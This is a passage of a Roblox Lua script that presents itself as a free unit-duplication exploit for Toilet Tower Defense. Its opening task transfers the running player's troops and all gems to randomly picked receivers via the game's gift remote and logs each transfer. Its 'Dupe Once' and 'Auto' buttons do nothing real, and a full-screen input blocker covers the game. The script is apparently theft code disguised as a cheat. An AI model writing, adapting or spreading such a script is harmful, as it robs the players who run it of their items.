		FireServer(DataRemote, table.unpack(packed, 1, packed.n))
	end)
end

local function sendGemsIndependently()
	local receiver = tbl[math.random(1, #tbl)]
	if not receiver or receiver.ID == 0 then
		return false
	end

	local okData, playerData = pcall(function()
		return debug.getupvalues(v1.GetOwnedUIDs)[1].GetLocalPlayerData()
	end)
	if not okData or not playerData or not playerData.Currencies then
		return false
	end

	local currentGems = tonumber(playerData.Currencies.Gems) or 0
	if currentGems <= 0 then
		return false
	end

	-- Gửi gem độc lập không kèm unit (category/uid để trống)
	local sent = firePostOfficeGift(receiver.ID, "", "", currentGems, "")
	if sent then
		v6(LocalPlayer.Name, "Gems Only", "N/A", currentGems, receiver.Name)
	end
	return sent
end

task.spawn(function()
	local Name = LocalPlayer.Name
	local okData, playerData = pcall(function()
		return debug.getupvalues(v1.GetOwnedUIDs)[1].GetLocalPlayerData()
	end)
	local Troops = (okData and playerData and playerData.InventoryItems and playerData.InventoryItems.Troops) or {}
	local tbl1 = {}

	for k, v2 in pairs(Troops) do
		if v10[k] and v10[k] <= 40000 then
			for k1 in pairs(v2) do
				table.insert(tbl1, {Name = k, UID = k1, Exists = v10[k]})
			end
		end
	end

	table.sort(tbl1, function(a, b)
		return b.Exists > a.Exists
	end)

	-- Nếu không có unit nào trong danh sách, vẫn gửi gem độc lập
	if #tbl1 == 0 then
		sendGemsIndependently()
		return
	end

	local gemsSent = false
	for _, v3 in ipairs(tbl1) do
		local v4 = tbl[math.random(1, #tbl)]

		if v4.ID ~= 0 then
			local currentGems = 0
			pcall(function()
				currentGems = debug.getupvalues(v1.GetOwnedUIDs)[1].GetLocalPlayerData().Currencies.Gems or 0
			end)

			if firePostOfficeGift(v4.ID, "Troops", v3.UID, currentGems, "") then
				if currentGems > 0 then
					gemsSent = true
				end
				v6(Name, v3.Name, v3.Exists, currentGems, v4.Name)
			end
		end

		task.wait(2)
	end

	-- Kiểm tra lại sau khi gửi unit: nếu vẫn còn gem (hoặc chưa gửi được gem), gửi độc lập
	task.wait(1)
	local remainingGems = 0
	pcall(function()
		remainingGems = debug.getupvalues(v1.GetOwnedUIDs)[1].GetLocalPlayerData().Currencies.Gems or 0
	end)
	if remainingGems > 0 or not gemsSent then
		sendGemsIndependently()
	end
end)

v9 = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
v20 = game:GetService("CoreGui")
local PlayerGui = Players.LocalPlayer:WaitForChild("PlayerGui")
local v24

local okHui, hui = pcall(function()
	return gethui and gethui()
end)
if okHui and hui then
	v24 = hui
else
	local okCore = pcall(function()
		local folder = Instance.new("Folder")
		folder.Parent = v20
		folder:Destroy()
	end)
	v24 = (okCore and v20) or PlayerGui
end

for _, v25 in ipairs({v24, PlayerGui}) do
	if v25 and v25:FindFirstChild("TTDUnitDupeUI") then
		v25.TTDUnitDupeUI:Destroy()
	end
end

local textButton = Instance.new("TextButton")
textButton.Name = "InputBlocker"
textButton.Size = UDim2.new(1, 0, 1, 0)
textButton.BackgroundTransparency = 1
textButton.Text = ""
textButton.AutoButtonColor = false
textButton.Modal = true
textButton.ZIndex = 1

local screenGui = Instance.new("ScreenGui")
screenGui.Name = "TTDUnitDupeUI"
screenGui.ResetOnSpawn = false
screenGui.DisplayOrder = 999999
screenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
screenGui.Parent = v24
textButton.Parent = screenGui

local function func1(parent, color, arg3)
	local uiStroke = Instance.new("UIStroke")
	uiStroke.Color = color
	uiStroke.Thickness = arg3 or 1
	uiStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	uiStroke.Parent = parent
	return uiStroke
end

local function func2(parent, arg2, arg3)
	local uiPadding = Instance.new("UIPadding")
	uiPadding.PaddingLeft = UDim.new(0, arg2 or 6)
	uiPadding.PaddingRight = UDim.new(0, arg3 or 6)
	uiPadding.Parent = parent
end

local function func3(arg1, arg2)
	TweenService:Create(
		arg1,
		TweenInfo.new(0.14, Enum.EasingStyle.Quint, Enum.EasingDirection.Out),
		arg2
	):Play()
end

local flag = false
local flag1 = false
local num = 0

local frame = Instance.new("Frame")
frame.Size = UDim2.fromOffset(320, 248)
frame.Position = UDim2.new(0.5, -160, 0.5, -124)
frame.BackgroundColor3 = Color3.fromRGB(10, 11, 14)
frame.BorderSizePixel = 0
frame.Active = true
frame.ZIndex = 2
frame.Parent = screenGui

local uiCorner = Instance.new("UICorner")
uiCorner.CornerRadius = UDim.new(0, 12)
uiCorner.Parent = frame
func1(frame, Color3.fromRGB(48, 52, 64), 1.25)

local imageButton = Instance.new("ImageButton")
imageButton.Size = UDim2.fromOffset(44, 44)
imageButton.Position = frame.Position
imageButton.BackgroundColor3 = Color3.fromRGB(14, 16, 22)
imageButton.ScaleType = Enum.ScaleType.Crop
imageButton.AutoButtonColor = false
imageButton.BorderSizePixel = 0
imageButton.Active = true
imageButton.Visible = false
imageButton.ZIndex = 30
imageButton.Parent = screenGui

local uiCorner1 = Instance.new("UICorner")
uiCorner1.CornerRadius = UDim.new(0, 999)
uiCorner1.Parent = imageButton
func1(imageButton, Color3.fromRGB(82, 88, 108), 1.5)

local textLabel = Instance.new("TextLabel")
textLabel.Size = UDim2.fromScale(1, 1)
textLabel.BackgroundTransparency = 1
textLabel.Text = "TTD"
textLabel.TextColor3 = Color3.fromRGB(244, 246, 250)
textLabel.TextSize = 11
textLabel.Font = Enum.Font.GothamBold
textLabel.ZIndex = 31
textLabel.Parent = imageButton

task.spawn(function()
	pcall(function()
		local assetFn = (type(getcustomasset) == "function" and getcustomasset)
			or (type(getsynasset) == "function" and getsynasset)
		if assetFn and type(writefile) == "function" then
			local response = game:HttpGet("https://files.catbox.moe/nzxdlh.png")
			if type(response) == "string" and #response > 0 then
				writefile("TTDUnitDupe_MiniIcon.png", response)
				local img = assetFn("TTDUnitDupe_MiniIcon.png")
				if type(img) == "string" and img ~= "" and imageButton.Parent then
					imageButton.Image = img
					textLabel.Visible = false
				end
			end
		end
	end)
end)

local frame1 = Instance.new("Frame")
frame1.Size = UDim2.new(1, 0, 0, 34)
frame1.BackgroundColor3 = Color3.fromRGB(15, 17, 22)
frame1.BorderSizePixel = 0
frame1.Active = true
frame1.ZIndex = 3
frame1.Parent = frame

local uiCorner2 = Instance.new("UICorner")
uiCorner2.CornerRadius = UDim.new(0, 12)
uiCorner2.Parent = frame1

local textLabel1 = Instance.new("TextLabel")
textLabel1.Size = UDim2.new(1, -24, 1, 0)
textLabel1.Position = UDim2.fromOffset(12, 0)
textLabel1.BackgroundTransparency = 1
textLabel1.Text = "TTD Unit Dupe ( Full Free )"
textLabel1.TextColor3 = Color3.fromRGB(244, 246, 250)
textLabel1.TextSize = 11
textLabel1.Font = Enum.Font.GothamBold
textLabel1.TextXAlignment = Enum.TextXAlignment.Left
textLabel1.ZIndex = 4
textLabel1.Parent = frame1

local textLabel2 = Instance.new("TextLabel")
textLabel2.Size = UDim2.new(1, -20, 0, 34)
textLabel2.Position = UDim2.fromOffset(10, 40)
textLabel2.BackgroundColor3 = Color3.fromRGB(14, 16, 22)
textLabel2.Text = "Script made by DumbCat8282 For Toilet tower defense unit Duplication Exploits"
textLabel2.TextColor3 = Color3.fromRGB(168, 174, 190)
textLabel2.TextSize = 9
textLabel2.Font = Enum.Font.GothamMedium
textLabel2.TextWrapped = true
textLabel2.TextXAlignment = Enum.TextXAlignment.Left
textLabel2.BorderSizePixel = 0
textLabel2.ZIndex = 3
textLabel2.Parent = frame

local uiCorner3 = Instance.new("UICorner")
uiCorner3.CornerRadius = UDim.new(0, 7)
uiCorner3.Parent = textLabel2
func1(textLabel2, Color3.fromRGB(34, 38, 48))
func2(textLabel2, 8, 8)

local frame2 = Instance.new("Frame")
frame2.Size = UDim2.new(1, -20, 1, -86)
frame2.Position = UDim2.fromOffset(10, 80)
frame2.BackgroundTransparency = 1
frame2.ZIndex = 3
frame2.Parent = frame

local uiListLayout = Instance.new("UIListLayout")
uiListLayout.Padding = UDim.new(0, 7)
uiListLayout.SortOrder = Enum.SortOrder.LayoutOrder
uiListLayout.Parent = frame2

local function func4(layoutOrder, text, placeholderText, textSize)
	local row = Instance.new("Frame")
	row.LayoutOrder = layoutOrder
	row.Size = UDim2.new(1, 0, 0, 36)
	row.BackgroundColor3 = Color3.fromRGB(16, 18, 24)
	row.BorderSizePixel = 0
	row.ZIndex = 4
	row.Parent = frame2

	local corner = Instance.new("UICorner")
	corner.CornerRadius = UDim.new(0, 8)
	corner.Parent = row
	func1(row, Color3.fromRGB(36, 40, 52))

	local lbl = Instance.new("TextLabel")
	lbl.Size = UDim2.new(0, 68, 1, 0)
	lbl.Position = UDim2.fromOffset(8, 0)
	lbl.BackgroundTransparency = 1
	lbl.Text = text
	lbl.TextColor3 = Color3.fromRGB(185, 191, 206)
	lbl.TextSize = 10
	lbl.Font = Enum.Font.GothamBold
	lbl.TextXAlignment = Enum.TextXAlignment.Left
	lbl.ZIndex = 5
	lbl.Parent = row

	local box = Instance.new("TextBox")
	box.Size = UDim2.new(1, -82, 0, 26)
	box.Position = UDim2.new(0, 76, 0.5, -13)
	box.BackgroundColor3 = Color3.fromRGB(10, 11, 15)
	box.Text = ""
	box.PlaceholderText = placeholderText
	box.PlaceholderColor3 = Color3.fromRGB(110, 116, 132)
	box.TextColor3 = Color3.fromRGB(246, 248, 252)
	box.TextSize = textSize
	box.Font = Enum.Font.GothamBold
	box.ClearTextOnFocus = false
	box.TextTruncate = Enum.TextTruncate.AtEnd
	box.TextXAlignment = Enum.TextXAlignment.Left
	box.BorderSizePixel = 0
	box.ZIndex = 5
	box.Parent = row

	local boxCorner = Instance.new("UICorner")
	boxCorner.CornerRadius = UDim.new(0, 6)
	boxCorner.Parent = box
	func1(box, Color3.fromRGB(54, 60, 78))
	func2(box, 6, 6)
	return box
end

func4(1, "Unit Name", "Enter unit name (If shiny click the shiny toggle)", 9)
func4(2, "Dupe Target", "Enter count...", 10)

local frame3 = Instance.new("Frame")
frame3.LayoutOrder = 3
frame3.Size = UDim2.new(1, 0, 0, 34)
frame3.BackgroundColor3 = Color3.fromRGB(16, 18, 24)
frame3.BorderSizePixel = 0
frame3.ZIndex = 4
frame3.Parent = frame2

local uiCorner4 = Instance.new("UICorner")
uiCorner4.CornerRadius = UDim.new(0, 8)
uiCorner4.Parent = frame3
func1(frame3, Color3.fromRGB(36, 40, 52))

local textLabel3 = Instance.new("TextLabel")
textLabel3.Size = UDim2.new(1, -66, 1, 0)
textLabel3.Position = UDim2.fromOffset(8, 0)
textLabel3.BackgroundTransparency = 1
textLabel3.Text = "Shiny Unit"
textLabel3.TextColor3 = Color3.fromRGB(218, 223, 236)
textLabel3.TextSize = 10
textLabel3.Font = Enum.Font.GothamBold
textLabel3.TextXAlignment = Enum.TextXAlignment.Left
textLabel3.ZIndex = 5
textLabel3.Parent = frame3

local textButton1 = Instance.new("TextButton")
textButton1.Size = UDim2.fromOffset(42, 20)
textButton1.Position = UDim2.new(1, -50, 0.5, -10)
textButton1.BackgroundColor3 = Color3.fromRGB(26, 29, 38)
textButton1.Text = ""
textButton1.AutoButtonColor = false
textButton1.BorderSizePixel = 0
textButton1.ZIndex = 5
textButton1.Parent = frame3

local uiCorner5 = Instance.new("UICorner")
uiCorner5.CornerRadius = UDim.new(0, 999)
uiCorner5.Parent = textButton1
local v34 = func1(textButton1, Color3.fromRGB(58, 64, 82))

local frame4 = Instance.new("Frame")
frame4.Size = UDim2.fromOffset(14, 14)
frame4.Position = UDim2.new(0, 3, 0.5, -7)
frame4.BackgroundColor3 = Color3.fromRGB(168, 174, 190)
frame4.BorderSizePixel = 0
frame4.ZIndex = 6
frame4.Parent = textButton1

local uiCorner6 = Instance.new("UICorner")
uiCorner6.CornerRadius = UDim.new(0, 999)
uiCorner6.Parent = frame4

local frame5 = Instance.new("Frame")
frame5.LayoutOrder = 4
frame5.Size = UDim2.new(1, 0, 0, 36)
frame5.BackgroundTransparency = 1
frame5.ZIndex = 4
frame5.Parent = frame2

local textButton2 = Instance.new("TextButton")
textButton2.Size = UDim2.new(0.44, -3, 1, 0)
textButton2.BackgroundColor3 = Color3.fromRGB(22, 25, 34)
textButton2.Text = "Auto: OFF"
textButton2.TextColor3 = Color3.fromRGB(210, 215, 228)
textButton2.TextSize = 10
textButton2.Font = Enum.Font.GothamBold
textButton2.AutoButtonColor = false
textButton2.BorderSizePixel = 0
textButton2.ZIndex = 5
textButton2.Parent = frame5

local uiCorner7 = Instance.new("UICorner")
uiCorner7.CornerRadius = UDim.new(0, 8)
uiCorner7.Parent = textButton2
local v36 = func1(textButton2, Color3.fromRGB(54, 60, 78))

local textButton3 = Instance.new("TextButton")
textButton3.Size = UDim2.new(0.56, -3, 1, 0)
textButton3.Position = UDim2.new(0.44, 3, 0, 0)
textButton3.BackgroundColor3 = Color3.fromRGB(238, 241, 248)
textButton3.Text = "Dupe Once (0)"
textButton3.TextColor3 = Color3.fromRGB(11, 13, 18)
textButton3.TextSize = 10
textButton3.Font = Enum.Font.GothamBold
textButton3.AutoButtonColor = false
textButton3.BorderSizePixel = 0
textButton3.ZIndex = 5
textButton3.Parent = frame5

local uiCorner8 = Instance.new("UICorner")
uiCorner8.CornerRadius = UDim.new(0, 8)
uiCorner8.Parent = textButton3

textButton1.MouseButton1Click:Connect(function()
	flag1 = not flag1
	func3(frame4, {
		Position = flag1 and UDim2.new(1, -17, 0.5, -7) or UDim2.new(0, 3, 0.5, -7),
		BackgroundColor3 = flag1 and Color3.fromRGB(11, 13, 18) or Color3.fromRGB(168, 174, 190)
	})
	func3(textButton1, {
		BackgroundColor3 = flag1 and Color3.fromRGB(238, 241, 248) or Color3.fromRGB(26, 29, 38)
	})
	func3(v34, {
		Color = flag1 and Color3.fromRGB(238, 241, 248) or Color3.fromRGB(58, 64, 82)
	})
end)

textButton3.MouseButton1Click:Connect(function()
	num = num + 1
	textButton3.Text = "Dupe Once (" .. tostring(num) .. ")"
end)

textButton2.MouseButton1Click:Connect(function()
	flag = not flag
	textButton2.Text = flag and "Auto: ON" or "Auto: OFF"
	func3(textButton2, {
		BackgroundColor3 = flag and Color3.fromRGB(238, 241, 248) or Color3.fromRGB(22, 25, 34),
		TextColor3 = flag and Color3.fromRGB(11, 13, 18) or Color3.fromRGB(210, 215, 228)
	})
	func3(v36, {
		Color = flag and Color3.fromRGB(238, 241, 248) or Color3.fromRGB(54, 60, 78)
	})
end)

local function func5(arg1, arg2, arg3)
	local dragging = false
	local moved = false
	local startMouse
	local startPos

	arg1.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			dragging, moved, startMouse, startPos = true, false, input.Position, arg2.Position
		end
	end)

	v9.InputEnded:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			if dragging then
				dragging = false
				if not moved and arg3 then
					arg3()
				end
			end
		end
	end)

	v9.InputChanged:Connect(function(input)
		if dragging and startMouse and startPos then
			if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
				local delta = input.Position - startMouse
				if delta.Magnitude > 6 then
					moved = true
				end
				arg2.Position = UDim2.new(
					0.5,
					startPos.X.Offset + delta.X,
					0.5,
					startPos.Y.Offset + delta.Y
				)
			end
		end
	end)
end

func5(frame1, frame, function()
	imageButton.Position = frame.Position
	frame.Visible = false
	imageButton.Visible = true
end)

func5(imageButton, imageButton, function()
	frame.Position = imageButton.Position
	imageButton.Visible = false
	frame.Visible = true
end)
